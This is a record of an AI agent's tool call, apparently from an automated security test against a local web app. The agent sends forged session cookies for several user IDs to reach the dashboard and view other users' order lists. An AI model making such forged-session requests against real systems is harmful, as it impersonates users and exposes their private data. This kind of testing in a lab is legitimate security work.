# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"expectations":"若 user 1 存在则显示其姓名","identifier":"dash_user1","params":{"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxfQ.aw13vA.JvU03D6FA4nTiVSQ87P9ZO8t0nk"},"method":"GET","save-packet":true,"timeout":10,"url":"http://127.0.0.1:32911/dashboard"},"reason":"伪造 user_id=1 的会话访问 dashboard","tool_name":"do_http_request"},{"expectations":"返回该用户订单列表","identifier":"orders_user1","params":{"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxfQ.aw13vA.JvU03D6FA4nTiVSQ87P9ZO8t0nk"},"method":"GET","save-packet":true,"timeout":10,"url":"http://127.0.0.1:32911/orders"},"reason":"伪造 user_id=1 查看其订单","tool_name":"do_http_request"},{"identifier":"orders_user10031","params":{"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxMDAzMX0.aw13vg.rayEstmBTzYrCvUh7sbaWGhBNeU"},"method":"GET","save-packet":true,"timeout":10,"url":"http://127.0.0.1:32911/orders"},"reason":"伪造 user_id=10031 查看订单","tool_name":"do_http_request"},{"identifier":"orders_user10033","params":{"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxMDAzM30.aw13vg.qtrwDcsLLKgRubbaC2yHoq3kvgE"},"method":"GET","save-packet":true,"timeout":10,"url":"http://127.0.0.1:32911/orders"},"reason":"伪造 user_id=10033 查看订单","tool_name":"do_http_request"}],"identifier":"test_forged_sessions"}
```

